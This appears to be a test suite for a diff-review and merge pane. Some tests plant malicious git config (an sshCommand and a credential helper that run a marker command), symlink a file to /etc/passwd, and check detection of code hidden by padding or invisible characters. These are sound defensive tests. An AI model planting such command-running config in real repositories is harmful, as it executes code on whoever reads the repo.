  expect([p.view.reads.state, p.view.reads.error]).toEqual(["failed", { says: "GitHub's diff couldn't be read.", details: "HTTP 502" }]);
  const views = () => p.calls.exec.filter((c) => c[0] === "gh" && c[2] === "view").length, before = views();
  p.view.reads.retry(p.cx);
  expect(p.view.reading()).toBe(true);
  await p.settle();
  expect([p.view.reads.state, views()]).toEqual(["failed", before + 1]);
  down = false;
  p.view.load(p.cx, false, { poll: true });
  await p.settle();
  expect([p.view.reads.state, p.view.files.length]).toEqual(["ready", 1]);
});

test("astrolabe-diff: a merge GitHub refuses keeps its words behind Details, and one that got no answer isn't called unmerged", async () => {
  for (const [answer, says] of [[() => ({ code: 1, stdout: "", stderr: "GraphQL: not allowed" }), "GitHub didn't merge it."], [() => { throw new Error("timed out"); }, "Couldn't tell if PR 212 merged. Look on GitHub before you try again."]] as const) {
    const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[1] === "merge" ? answer() : repoExec()(cmd, args) });
    p.view.init({}, p.cx);
    await p.settle();
    p.view.merge(p.cx); p.view.merge(p.cx);
    await p.settle();
    expect(p.view.merges.error.says).toBe(says);
    expect(p.view.merges.error.details).toMatch(/not allowed|timed out/);
  }
});

test("astrolabe-diff: a note's Try again waits for the message going out, so nothing is sent twice", async () => {
  const agents = [agent("t1", "p1", "tabA", "working")], panes = [{ pane: "p1", branch: "auth-fix", cwd: "/repo" }];
  const p = await pane({ agents, panes, exec: topLevel({ "/repo": "/repo" }) });
  showing(p.view); p.view.pr = null;
  const note: any = { id: 1, path: "src/a.ts", line: 3, side: "new", text: "Check this", sent: false, target: p.view.targetKey() };
  p.view.notes = [note];
  p.view.send(review.noteMessage(note, null), [note], p.cx);
  await p.settle();
  expect(p.view.acts.notes.of(1).state).toBe("failed");
  agents[0] = agent("t1", "p1", "tabA", "idle");
  p.view.askFix(p.cx);
  p.view.acts.notes.of(1).retry(p.cx);
  await p.settle();
  expect(p.calls.hc.length).toBe(1);
  // It went out with the rest, so its old failure isn't drawn. Tab would stop on a Try again nobody sees.
  expect([note.sent, p.view.acts.notes.of(1).state]).toEqual([true, "failed"]);
  p.view.acts.notes.of(1).line = () => { throw new Error("built"); };
  expect(() => p.view.noteCard(note, {}, null, null)).not.toThrow();
});

test("astrolabe-diff: a stopped Send leaves the agent as known as it was", async () => {
  const panes = [{ pane: "p1", branch: "auth-fix", cwd: "/repo" }];
  const p = await pane({ agents: [agent("t1", "p1", "tabA", "idle")], panes, exec: () => new Promise((ok) => setTimeout(() => ok({ code: 0, stdout: "/repo\n", stderr: "" }), 5)) });
  showing(p.view); p.view.pr = null;
  const note: any = { id: 1, path: "src/a.ts", line: 3, side: "new", text: "Check this", sent: false, target: p.view.targetKey() };
  p.view.send(review.noteMessage(note, null), [note], p.cx);
  p.view.sending.stop(p.cx);
  await p.settle();
  expect([p.view.sending.state, p.calls.hc.length, p.view.sendGate().block]).toEqual(["stopped", 0, null]);
});

test("astrolabe-diff: a mode switch that fails stays failed until a read has filled the pane", async () => {
  let bad = false;
  const p = await pane({ exec: (cmd, args) => bad && args.includes("--numstat") ? { code: 1, stdout: "", stderr: "fatal: bad object" } : repoExec()(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  bad = true;
  p.view.setMode("commits", p.cx);
  await p.settle();
  expect(p.view.reads.state).toBe("failed");
  p.view.load(p.cx, false, { poll: true });
  await p.settle();
  expect(p.view.reads.state).toBe("failed");
  bad = false;
  p.view.load(p.cx, false, { poll: true });
  await p.settle();
  expect(p.view.reads.state).toBe("ready");
});

test("astrolabe-diff: closing a note keeps what was typed for its line, and no other", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  let typed = "";
  p.view.input = { value: () => typed, set_value: (v: string) => { typed = v; }, focus() {} };
  const [one, two] = p.view.rows.filter((r: any) => r.number !== undefined);
  p.view.startNote(one, p.cx);
  typed = "half a tho";
  p.view.startNote(two, p.cx); // another line, with this one unsaved
  expect([typed, p.view.editing.draft]).toEqual(["", false]);
  p.view.startNote(one, p.cx);
  expect([typed, p.view.editing.draft]).toEqual(["half a tho", true]);
  p.view.handle = { focus() {} };
  p.view.saveNote(p.cx);
  p.view.startNote(one, p.cx);
  expect([typed, p.view.notes.length]).toEqual(["", 1]);
});

test("astrolabe-diff: Merge's result stays in the footer after the reload it starts", async () => {
  let state: Record<string, unknown> = {};
  const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[1] === "view" ? ghView(state)(cmd, args) : repoExec()(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  p.view.merge(p.cx);
  state = { headRefOid: "c".repeat(40) };
  p.view.merge(p.cx);
  await p.settle();
  expect(p.view.merges.error.says).toMatch(/^Not merged\. New commits arrived/);
  // Try again asks for the press again: it never merges by itself.
  p.view.merges.retry(p.cx);
  await p.settle();
  expect([merges(p.calls).length, p.view.merges.state]).toEqual([0, "ready"]);
});

test("astrolabe-diff: a refused repo leaves nothing of the last one on screen", async () => {
  let promisor: string | undefined;
  const p = await pane({ exec: (cmd, args) => repoExec({ promisor })(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.repo).toBe("me/app");
  promisor = "local\0remote.origin.vcs\nfoo\0";
  p.view.load(p.cx);
  await p.settle();
  expect(p.view.message).toMatch(/remote helper/);
  expect([p.view.repo, p.view.branch, p.view.pr, p.view.files.length]).toEqual([null, null, null, 0]);
});

test("astrolabe-diff: Merge's confirmation names the repo it merges into", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  p.view.merge(p.cx);
  expect(p.view.armed?.pr.repo).toBe("me/app");
  const main = await readFile(new URL("main.js", dir), "utf8");
  expect(main).toContain("`Merge PR ${this.armed.pr.number} into ${visible(this.armed.pr.repo)} ${visible(this.armed.pr.base)}?`");
});

// Repo config an agent could write: a promisor remote whose ssh command leaves a marker. Without
// NO_FETCH, reading a missing object runs it (the control); with NO_FETCH it doesn't.
test.skipIf(process.platform === "win32")("astrolabe-diff: with NO_FETCH, a missing object never starts a fetch, whatever the repo's config says", async () => {
  const { mkdtempSync, existsSync, rmSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const root = mkdtempSync(join(tmpdir(), "astrolabe-diff-lazy-")), marker = join(root, "ran");
  const env = { ...process.env, GIT_CONFIG_GLOBAL: join(root, "no-global"), GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
  const git = (args: string[]) => Bun.spawnSync(["git", ...args], { cwd: root, env }).exitCode;
  try {
    git(["init", "-q"]); git(["commit", "-q", "--allow-empty", "-m", "one"]);
    for (const [k, v] of [["core.repositoryformatversion", "1"], ["remote.origin.url", "ssh://example.invalid/x"], ["remote.origin.promisor", "true"], ["protocol.ssh.allow", "always"], ["core.sshCommand", `touch '${marker}'; false`]]) git(["config", k, v]);
    const missing = "1111111111111111111111111111111111111111^{commit}";
    git([...review.NO_FETCH, "cat-file", "-e", missing]);
    expect(existsSync(marker)).toBe(false);
    git(["cat-file", "-e", missing]);
    expect(existsSync(marker)).toBe(true);
    // A protocol git ships but is rarely used (ftp), through a proxy whose credentials a helper
    // fills before any connection.
    rmSync(marker);
    for (const [k, v] of [["remote.origin.url", "ftp://127.0.0.1:9/x"], ["protocol.ftp.allow", "always"], ["http.proxy", "http://u@127.0.0.1:9"], ["credential.helper", `!touch '${marker}'`]]) git(["config", k, v]);
    git([...review.NO_FETCH, "cat-file", "-e", missing]);
    expect(existsSync(marker)).toBe(false);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("astrolabe-diff: GitHub's diff blocks Merge for a binary file, short totals, or a failed read, and the old view goes", async () => {
  const bin = GH_DIFF + "diff --git a/deploy.sh b/deploy.sh\nindex 1..2 100755\nBinary files a/deploy.sh and b/deploy.sh differ\n";
  const withPr = (state: Record<string, unknown>, opts = {}) => (cmd: string, args: string[]) => cmd === "gh" && args[1] === "view" ? ghView(state)(cmd, args) : repoExec(opts)(cmd, args);
  const b = await pane({ exec: withPr({ changedFiles: 2 }, { ghDiff: bin }) });
  b.view.init({}, b.cx);
  await b.settle();
  expect(b.view.cut).toEqual(["deploy.sh: binary, not shown"]);
  expect(b.view.mergeOff()).toMatch(/binary, not shown/);
  const totals = await pane({ exec: withPr({ additions: 5, deletions: 0 }) });
  totals.view.init({}, totals.cx);
  await totals.settle();
  expect(totals.view.cut).toEqual(["GitHub's diff shows +1 -0 of +5 -0"]);
  const whole = await pane({ exec: withPr({}) });
  whole.view.init({}, whole.cx);
  await whole.settle();
  expect(whole.view.mergeOff()).toBeNull();
  const unknown = await pane({ exec: withPr({ additions: null }) });
  unknown.view.init({}, unknown.cx);
  await unknown.settle();
  expect(unknown.view.cut).toEqual(["GitHub didn't give the PR's file and line counts"]);
  // A new head whose diff GitHub won't give: nothing of the old head stays, and Merge says why.
  let head = SHA_B, down = false;
  const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[0] === "api" && down ? { code: 1, stdout: "", stderr: "HTTP 502" } : withPr({ headRefOid: head })(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.files.length).toBe(1);
  head = "c".repeat(40); down = true;
  p.view.load(p.cx);
  await p.settle();
  expect([p.view.files.length, p.view.rows.length, p.view.shown ?? null]).toEqual([0, 0, null]);
  expect(p.view.mergeOff()).toBe("GitHub's diff couldn't be read");
  down = false;
  p.view.load(p.cx);
  await p.settle();
  expect(p.view.mergeOff()).toBeNull();
});

test("astrolabe-diff: Merge stays off when the drawn PR isn't the PR in the header", async () => {
  const p = await pane({ exec: repoExec() });
  p.view.init({}, p.cx);
  await p.settle();
  expect(p.view.mergeOff()).toBeNull();
  p.view.pr = { ...p.view.pr, number: 213 };
  expect(p.view.mergeOff()).toBe("Loading");
});

// The parser against real git output: a path with a space, a non-ASCII path, a rename, a mode
// change, a type change and a binary file, as GitHub's diff (plain `git diff`) writes them.
test("astrolabe-diff: GitHub-style diffs parse as git counts them", async () => {
  const { mkdtempSync, writeFileSync, rmSync, symlinkSync, unlinkSync } = await import("node:fs");
  const { tmpdir } = await import("node:os");
  const { join } = await import("node:path");
  const root = mkdtempSync(join(tmpdir(), "astrolabe-diff-parse-"));
  const env = { ...process.env, GIT_CONFIG_GLOBAL: join(root, "no-global"), GIT_CONFIG_NOSYSTEM: "1", GIT_AUTHOR_NAME: "t", GIT_AUTHOR_EMAIL: "t@t", GIT_COMMITTER_NAME: "t", GIT_COMMITTER_EMAIL: "t@t" };
  const git = (args: string[]) => Bun.spawnSync(["git", ...args], { cwd: root, env }).stdout.toString();
  try {
    git(["init", "-q"]); git(["config", "core.quotePath", "true"]);
    writeFileSync(join(root, "my f.txt"), "a\n"); writeFileSync(join(root, "café.ts"), "a\n"); writeFileSync(join(root, "old name.md"), "same\nsame\nsame\n");
    writeFileSync(join(root, "run.sh"), "echo a\n"); writeFileSync(join(root, "data.bin"), "x\n"); writeFileSync(join(root, "link"), "plain\n");
    git(["add", "."]); git(["commit", "-qm", "base"]);
    const base = git(["rev-parse", "HEAD"]).trim();
    writeFileSync(join(root, "my f.txt"), "b\n"); writeFileSync(join(root, "café.ts"), "b\nc\n");
    git(["mv", "old name.md", "new name.md"]);
    writeFileSync(join(root, "data.bin"), "x\0y\n");
    const posix = process.platform !== "win32";
    if (posix) { unlinkSync(join(root, "link")); symlinkSync("/etc/passwd", join(root, "link")); }
    git(["add", "-A"]); git(["update-index", "--chmod=+x", "run.sh"]); git(["commit", "-qm", "head"]);
    const files = review.parseUnified(git(["diff", "-M", `${base}...HEAD`]));
    const want: any[] = [["café.ts", 2, 1, false], ["data.bin", 0, 0, true]];
    if (posix) want.push(["link", 1, 1, false]);
    want.push(["my f.txt", 1, 1, false], ["new name.md", 0, 0, false], ["run.sh", 0, 0, false]);
    expect(files.map((f: any) => [f.path, f.add, f.del, f.binary])).toEqual(want);
    for (const f of files) expect(`${f.path}: ${f.lines.length > 0}`).toBe(`${f.path}: true`);
    expect(files.find((f: any) => f.path === "run.sh").lines).toEqual(["old mode 100644", "new mode 100755"]);
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

test("astrolabe-diff: every invisible character is drawn as an escape", () => {
  const missed: string[] = [];
  for (let c = 0; c <= 0x10ffff; c++) {
    if (c >= 0xd800 && c <= 0xdfff) continue;
    const ch = String.fromCodePoint(c);
    if (/[\p{Default_Ignorable_Code_Point}\p{Cc}\p{Cf}\p{Zl}\p{Zp}]/u.test(ch) && review.visible(ch) === ch) missed.push(c.toString(16));
  }
  expect(missed).toEqual([]);
  // The Hangul fillers are valid in a JS identifier; one must never read as nothing.
  expect(review.visible("const { a, \uffa0 } = q")).toBe("const { a, \\u{ffa0} } = q");
  expect(review.visible("\u2800")).toBe("\\u{2800}");
});

test("astrolabe-diff: a line that pushes code out of sight with blank columns keeps Merge off", async () => {
  expect(review.displayWidth("ab")).toBe(2);
  expect(review.displayWidth("\u3000\u3000x")).toBe(25);
  // Only ASCII and Latin-1 are sure to be one column; a mark, a math operator or Cyrillic may
  // come from a fallback font at any width.
  expect(review.displayWidth("\u00e9\u0301\u0436")).toBe(25);
  expect(review.displayWidth("\u22d8\u01c4\ufdfd")).toBe(36);
  expect(review.blanks(" a\tb ")).toEqual({ ink: 2, blank: 4 });
  expect(review.blankRun("x\t\ty")).toBe(7);
  const hide = (pad: string) => `diff --git a/src/a.ts b/src/a.ts\nindex 1..2 100644\n--- a/src/a.ts\n+++ b/src/a.ts\n@@ -1,1 +1,2 @@\n x\n+${pad}run()\n`;
  for (const [pad, cuts] of [["\t".repeat(40), true], ["\u3000".repeat(70), true], [" ".repeat(100), false]] as [string, boolean][]) {
    const p = await pane({ exec: repoExec({ ghDiff: hide(pad) }) });
    p.view.init({}, p.cx);
    await p.settle();
    expect(`${JSON.stringify(pad.slice(0, 1))}: ${p.view.cut.includes("src/a.ts: a line with 120+ blank columns")}`).toBe(`${JSON.stringify(pad.slice(0, 1))}: ${cuts}`);
    expect(p.view.mergeOff() === null).toBe(!cuts);
  }
});

test("astrolabe-diff: Merge refuses when the base branch moved after the pane drew the PR", async () => {
  let state: Record<string, unknown> = {};
  const p = await pane({ exec: (cmd, args) => cmd === "gh" && args[1] === "view" ? ghView(state)(cmd, args) : repoExec()(cmd, args) });
  p.view.init({}, p.cx);
  await p.settle();
  p.view.merge(p.cx);
  state = { baseRefOid: "d".repeat(40) };
  p.view.merge(p.cx);
  await p.settle();
  expect(p.calls.exec.some((c) => c[0] === "gh" && c[2] === "merge")).toBe(false);
  expect(p.view.merges.error.says).toMatch(/main moved since this pane drew the PR/);
});

test("astrolabe-diff: sparse padding, stacked marks and hidden path ends keep Merge off; the row box is an upper bound", async () => {
  const one = (line: string, path = "src/a.ts") => `diff --git a/${path} b/${path}\nindex 1..2 100644\n--- a/${path}\n+++ b/${path}\n@@ -1,1 +1,2 @@\n x\n+${line}\n`;
  const cutsFor = async (diff: string) => {
    const p = await pane({ exec: repoExec({ ghDiff: diff }) });
    p.view.init({}, p.cx);
    await p.settle();
    return p;
  };
  const sparse = await cutsFor(one("const ok = true;" + (" ".repeat(119) + ";").repeat(30) + " run()"));
  expect(sparse.view.cut).toContain("src/a.ts: a long line that is mostly blank");
  expect(sparse.view.mergeOff()).not.toBeNull();
  // Characters counted wide can't dilute the blank share: ink is counted one per character.
  const diluted = await cutsFor(one("const ok = true; //" + (" ".repeat(119) + "\u0561".repeat(7)).repeat(18) + " run()"));
  expect(diluted.view.cut).toContain("src/a.ts: a long line that is mostly blank");
  // Characters a fallback font may draw wide size the box as 12 columns each.
  const ops = await cutsFor(one('x = "' + "\u22d8".repeat(300) + '"; run()'));
  expect(ops.view.longest).toBeGreaterThanOrEqual(3600);
  const marks = await cutsFor(one("x" + "\u0336\u0489\u20dd".repeat(20)));
  expect(marks.view.cut).toContain("src/a.ts: stacked combining marks");
  const path = await cutsFor(one("ok", `tests/data.txt${" ".repeat(60)}/conftest.py`));
  expect(path.view.cut.some((c: string) => c.endsWith("a path with a hidden end"))).toBe(true);
  // A wide glyph: the box is sized for 12 columns each, so nothing lands past it.
  const wide = await cutsFor(one("/*" + "\ufdfd".repeat(100) + "*/ run()"));
  expect(wide.view.cut).toEqual([]);
  expect(wide.view.longest).toBeGreaterThanOrEqual(1200);
  // Ordinary long prose, like this repo's changelog lines, still merges.
  const prose = await cutsFor(one("- **Merge** is drawn off, with the reason as a tooltip, unless ".repeat(25)));
  expect(prose.view.cut).toEqual([]);
});

for (const own of [true, false]) test(`astrolabe-diff: the open file's whole path is drawn above its diff and as the list row's tooltip (${own ? "the look" : "a plain theme"})`, async () => {
  const children: string[] = [], tips: string[] = [];
  const el = (): any => new Proxy(() => {}, {
    get: (_t, k) => {
      if (typeof k !== "string") return undefined;
      if (k === "when") return (c: unknown, f: (e: any) => any) => (c ? f(el()) : el());
      if (k === "hover") return (f: (s: any) => any) => (f(el()), el());
      if (k === "child") return (x: unknown) => { if (typeof x === "string") children.push(x); return el(); };
      if (k === "tooltip") return (x: unknown) => { if (typeof x === "string") tips.push(x); return el(); };
      return () => el();
    },
  });
  const long = "tests/fixtures/snapshot-data-for-a-very-long-case-name-that-the-list-truncates/conftest.py";
  const p = await pane({});
  const v = p.view;
  showing(v);
  Object.assign(v, { files: [{ path: long, add: 1, del: 0, binary: false }], open: long, range: { from: SHA_A, to: SHA_B } });
  v.setLines(["@@ -1 +1 @@", "+x"]);
  Object.setPrototypeOf(v, await strictPane(el, () => {}, own));
  v.filter.text = (_t: any, text: string) => text; // it draws with the first pane's stand-ins
  v.render({ notify() {} });
  // Once in the (truncated) list row, once whole above the diff.
  expect(children.filter((c) => c === long).length).toBe(2);
  expect(tips).toContain(long);
});

test("astrolabe-diff: a caller's repo must be the folder's origin, in any case", async () => {
  const other = await pane({ props: { bare: true, folder: "/repo", pr: 212, repo: "someone/app" }, exec: repoExec() });
  other.view.init({}, other.cx);
  await other.settle();
  expect(other.view.pr).toBeNull();
  expect(other.view.message).toMatch(/origin is me\/app, not someone\/app/);
  expect(other.calls.exec.some((c: any[]) => c[0] === "gh")).toBe(false);
  const same = await pane({ props: { bare: true, folder: "/repo", pr: 212, repo: "Me/App" }, exec: repoExec() });
  same.view.init({}, same.cx);
  await same.settle();
  expect(same.view.pr?.number).toBe(212);
  // An empty repo prop is no repo: the folder's origin decides.
  const empty = await pane({ props: { bare: true, folder: "/repo", repo: "" }, exec: repoExec() });
  empty.view.init({}, empty.cx);
  await empty.settle();
  expect(empty.view.repo).toBe("me/app");
});

test("astrolabe-diff: a PR is from a fork unless GitHub says it isn't", () => {
  expect(pr().crossRepo).toBe(true);
  expect(pr({ isCrossRepository: true }).crossRepo).toBe(true);
  expect(pr({ isCrossRepository: false }).crossRepo).toBe(false);
  expect(review.PR_FIELDS.split(",")).toContain("isCrossRepository");
});

test("astrolabe-diff: the commits as stops: seen, where you looked, new, and only what fits", () => {
  const commits = Array.from({ length: 10 }, (_, i) => ({ sha: `sha${i}`, parents: i ? [`sha${i - 1}`] : ["base"], subject: `s${i}` }));
  const words = (r: any) => r.stops.map((s: any) => `${s.index}:${s.word}`);
  const four = commits.slice(0, 4);
  expect(words(stops.stopsOf(four, "sha1", null, 5))).toEqual(["0:seen", "1:looked", "2:new", "3:new"]);
  // A first look, or a look at a commit that isn't here (a rewritten history): no words.
  for (const look of [null, "gone"]) expect(words(stops.stopsOf(four, look, null, 5))).toEqual(["0:null", "1:null", "2:null", "3:null"]);
  // Too many: around the last look, with the rest counted.
  expect(stops.stopsOf(commits, "sha4", null, 4)).toMatchObject({ earlier: 3, later: 3, stops: [{ index: 3 }, { index: 4 }, { index: 5 }, { index: 6 }] });
  // With no look the newest show; the picked commit always does.
  expect(stops.stopsOf(commits, null, null, 4)).toMatchObject({ earlier: 6, later: 0 });
  for (let picked = 0; picked < 10; picked++) for (const room of [0, 1, 2, 3, 7, 50, NaN]) {
    const got = stops.stopsOf(commits, "sha9", picked, room);
    expect(got.stops.some((s: any) => s.index === picked)).toBe(true);
    expect(got.earlier + got.stops.length + got.later).toBe(10);
  }
  // A branch merged in after the look, with an older date, sits before it and is still new.
  const merged = [{ sha: "one", parents: ["base"] }, { sha: "side", parents: ["base"] }, { sha: "looked", parents: ["one"] }, { sha: "merge", parents: ["looked", "side"] }];
  expect(words(stops.stopsOf(merged, "looked", null, 5))).toEqual(["0:seen", "1:new", "2:looked", "3:new"]);
  expect(stops.stopsOf([], "sha1", null, 5)).toEqual({ stops: [], earlier: 0, later: 0 });
});

test("astrolabe-diff: a click on a stop reviews that commit alone", async () => {
  const p = await pane({});
  showing(p.view);
  let loads = 0;
  Object.assign(p.view, { commits: [{ sha: SHA_A, subject: "one" }, { sha: SHA_B, subject: "two" }], reloadFiles() { loads++; } });
  p.view.pickCommit(1, p.cx);
  expect([p.view.mode, p.view.commitIndex, loads]).toEqual(["commits", 1, 1]);
  p.view.pickCommit(1, p.cx);   // already on screen
  p.view.pickCommit(7, p.cx);   // gone
  expect([p.view.commitIndex, loads]).toEqual([1, 1]);
});

test("astrolabe-diff: the line gets the commit on screen, and the files their picks, so its stops show", async () => {
  let look: any;
  const p = await pane({ drawn: (x) => { look = x; } });
  p.view.init({}, p.cx);
  await p.settle();
  showing(p.view);
  Object.assign(p.view, { commits: [{ sha: SHA_A, parents: [], subject: "one" }, { sha: SHA_B, parents: [SHA_A], subject: "two" }], lastLook: SHA_A, reloadFiles() {} });
  const drawn = () => { p.view.render(p.cx); return [look.picked, stops.stopsOf(look.commits, look.lastLook, look.picked, 5).stops.map((s: any) => s.word), look.filePicked("src/a.ts")]; };
  expect(drawn()).toEqual([null, ["looked", "new"], false]);
  p.view.pickCommit(1, p.cx);
  expect(drawn()).toEqual([1, ["looked", "new"], false]);
});

test("astrolabe-diff: a caller can name the file to start on", async () => {
  const two = [`diff --git a/src/a.ts b/src/a.ts\n@@ -1,1 +1,2 @@\n x\n+y\n`, `diff --git a/src/b.ts b/src/b.ts\n@@ -1,1 +1,2 @@\n x\n+z\n`].join("");
  for (const [file, open] of [["src/b.ts", "src/b.ts"], ["src/gone.ts", "src/a.ts"], [undefined, "src/a.ts"]]) {
    const p = await pane({ props: { bare: true, folder: "/repo", file }, exec: repoExec({ ghDiff: two }) });
    p.view.init({}, p.cx);
    await p.settle();
    expect(p.view.open).toBe(open);
  }
});

test("astrolabe-diff: a line's menu and keys note, open and copy it, and old lines' do nothing", async () => {
  const p = await pane({ exec: repoExec() }), copied: string[] = [], cx = { ...p.cx, write_to_clipboard: (t: string) => copied.push(t) };
  p.view.init({}, p.cx);
  await p.settle();
  const names = (id: string) => { p.calls.run.length = 0; p.view.list.at = id; p.view.list.show(false); return p.calls.run[0]?.[1].items.map((x: any) => (x === null ? "-" : x.label)) ?? []; };
  const press = (key: string) => { p.view.render(p.cx); p.view.list.hear(`row-${key}:${Date.now()}`, cx); };
  p.view.open = "src/a.ts"; p.view.setLines(["@@ -8,2 +8,2 @@", " keep", "-old", "+new"]); p.view.render(p.cx);
  const gen = p.view.rowsGen;
  expect(names(`${gen}:2`)).toEqual(["Add a note", "Open file here", "-", "Copy line", "Copy path and line"]);
  expect(names(`${gen}:0`)).toEqual([]);
  expect(names("file:src/a.ts")).toEqual(["Open", "Open file beside", "-", "Copy path", "Copy full path", "Mention in Chat", "Put path in the terminal"]);
  expect(names("pr")).toEqual(["Open on GitHub", "-", "Copy link"]);
  p.view.pr = null;
  expect(names("pr")).toEqual([]);
  p.view.list.at = null;
  press("down"); press("copy"); press("down"); press("down"); press("copy"); press("long");
  expect(copied).toEqual(["keep", "new", "src/a.ts:9"]);
  p.calls.run.length = 0;
  p.view.list.items(p.view.list.at)[1].run(cx);
  p.view.list.items(`${gen}:2`)[1].run(cx); // the old side has no line in the file as it is
  expect(p.calls.run.map(([c, a]: any) => [c, a.mod, a.props.file, a.props.line])).toEqual([["pane.split", "files", "src/a.ts", 9], ["pane.split", "files", "src/a.ts", undefined]]);
  press("open"); expect(p.view.editing).toMatchObject({ line: 9, side: "new" });
  p.view.closeNote(); p.view.range = { from: SHA_A, to: SHA_C }; p.calls.run.length = 0;
  p.view.list.items(`${gen}:3`)[1].run(cx); // not the commit checked out: its line numbers are another file's
  expect((p.calls.run[0] as any)[1].props.line).toBeUndefined();
  p.view.setLines(["@@ -1 +1,2 @@", "+\tif x\t{", "+a\u202eb"]);
  for (const i of [1, 2]) p.view.list.items(`${p.view.rowsGen}:${i}`)[3].run(cx);
  expect(copied.splice(3)).toEqual(["\tif x\t{", "a\\u{202e}b"]); // tabs as they are; what can't be seen, spelled out
  p.view.setLines(["@@ -1 +1 @@", "+x"]); press("copy");
  expect([copied.length, names(`${gen}:1`)]).toEqual([3, []]);
});

test("astrolabe-diff: typing filters the files; the arrows and Return go over what is left, and Merge still counts them all", async () => {
  const p = await pane({ exec: repoExec() }), send = (key: string) => p.hears(`${key}:${Date.now()}`, cx);
  const timers: any[] = [], cx: any = { ...p.cx, timer: { every() {}, after: (_ms: number, f: any) => timers.push(f) } };
  p.view.init({}, p.cx);
  await p.settle();
  p.view.files = ["src/a.ts", "docs/B.md", "src/b.ts"].map((path) => ({ path, add: 1, del: 0, lines: ["@@ -1 +1 @@", "+x"] }));
  p.view.open = "src/a.ts"; p.view.setLines(["@@ -8 +8 @@", "+x"]); p.view.render(p.cx);
  let words = "";
  p.view.filter.input = { set_value: (s: string) => { words = s; }, value: () => words, focus() {}, set_selected_range() {} };
  send("find"); expect([p.view.filter.shown, p.view.find.shown]).toEqual([false, true]); p.view.find.shown = false; // Find's
  send("filter-62"); p.view.render(p.cx); // b
  expect([p.view.shownFiles.map((f: any) => f.path), p.view.list.at]).toEqual([["docs/B.md", "src/b.ts"], "file:docs/B.md"]);
  send("row-down"); send("row-open"); p.view.render(p.cx);
  expect([p.view.open, p.view.list.at, p.view.files.length]).toEqual(["src/b.ts", "file:src/b.ts", 3]); // opening one keeps the place
  p.view.setLines(["@@ -8 +8,2 @@", "+x", "+y"]); p.view.render(p.cx); const line = p.view.lineIds.ids[0];
  p.view.list.pressed(line); p.view.render(p.cx); send("row-down"); // a line pressed has the keys, with the filter still on
  expect([p.view.list.at, p.view.shownFiles.length]).toEqual([p.view.lineIds.ids[1], 2]);
  p.view.filter.close(cx); p.view.render(p.cx);
  expect([p.view.shownFiles.length, p.view.list.at]).toEqual([3, null]);
});

test("astrolabe-diff: several files are picked for one menu, beside the lines the arrows go over", async () => {
  const p = await pane({ exec: repoExec() }), copied: string[] = [], cx: any = { ...p.cx, write_to_clipboard: (s: string) => copied.push(s) };
  p.view.init({}, p.cx);
  await p.settle();
  p.view.files = ["src/a.ts", "docs/B.md", "diff --git odd", "src/b.ts"].map((path) => ({ path, add: 1, del: 0, lines: ["@@ -1 +1 @@", "+x"] }));
  p.view.open = "src/a.ts"; p.view.setLines(["@@ -8 +8 @@", "+x"]); p.view.render(p.cx);
  const { list } = p.view, opened: string[] = [];
  const click = (path: string, held: any = {}) => { list.click(`file:${path}`, () => opened.push(path))({ modifiers: held }, cx); p.view.render(p.cx); };
  click("docs/B.md", { platform: true }); click("src/b.ts", { platform: true }); click("diff --git odd", { control: true });
  expect([list.picks(), opened]).toEqual([["file:docs/B.md", "file:src/b.ts"], []]);
  p.calls.run.length = 0; list.show(false);
  expect(p.calls.run[0][1].items.map((x: any) => x.label)).toEqual(["Copy 2 paths", "Copy 2 full paths", "Mention 2 in Chat", "Put 2 paths in the terminal"]);
  list.menu.items[2].run(cx);
  expect(p.calls.run[1]).toEqual(["terminal.put_path", { path: ["/repo/docs/B.md", "/repo/src/b.ts"], pane: "chat" }]);
  p.hears(`row-copy:${Date.now()}`, cx); expect(copied).toEqual(["docs/B.md\nsrc/b.ts"]);
  click("src/a.ts", { shift: true }); expect(list.picks()).toEqual(["file:src/a.ts", "file:docs/B.md", "file:src/b.ts"]); // never the header
  click("src/a.ts"); expect([list.picks(), opened]).toEqual([[], ["src/a.ts"]]);
  // The file a click opened is taken along with the next, and a new reading of the diff keeps the picks.
  list.pressed("file:src/a.ts"); click("src/a.ts"); p.view.setLines(["@@ -8 +8 @@", "+y"]); p.view.render(p.cx);
  click("docs/B.md", { platform: true }); p.view.setLines(["@@ -8 +8 @@", "+z"]); p.view.render(p.cx);
  expect(list.picks()).toEqual(["file:src/a.ts", "file:docs/B.md"]);
  // On a line, ⇧ and an arrow pick no file, and a click lets go.
  p.view.clickRow(p.view.lineIds.ids[0], cx); p.view.render(p.cx); expect(list.picks()).toEqual([]);
  p.hears(`row-grow-down:${Date.now()}`, cx); expect([list.picks(), list.at]).toEqual([[], p.view.lineIds.ids[0]]);
});

test("astrolabe-diff: ⌘F looks in the open file's lines, scrolls to one and marks it; other keys reach the lines", async () => {
  const p = await pane({}); showing(p.view);
  const went: any[] = []; p.view.lineScroll.scroll_to_item = (...a: any[]) => went.push(a);
  const box: any = { text: "", on(k: string, f: any) { box[k] = f; }, value: () => box.text, focus() {} };
  const hear = p.hears;
  expect(hear(`find:${Date.now()}`, p.cx)).toBe(true); expect(p.view.find.shown).toBe(false); // no lines yet
  p.view.open = "src/a.ts"; p.view.setLines(["@@ -1 +1 @@ total", "-let total = 1;", "+let sum = total + total;"]);
  p.view.find.input = box; p.view.find.shown = true;
  box.text = "TOTAL"; p.view.find.typed(p.cx); await p.settle();
  expect([p.view.find.says(), went]).toEqual(["1 / 4", [[0, "center"]]]);
  p.view.find.step(-1, p.cx);
  expect([p.view.find.says(), went.at(-1), p.view.found]).toEqual(["4 / 4", [2, "center"], { line: 2, column: 18 }]);
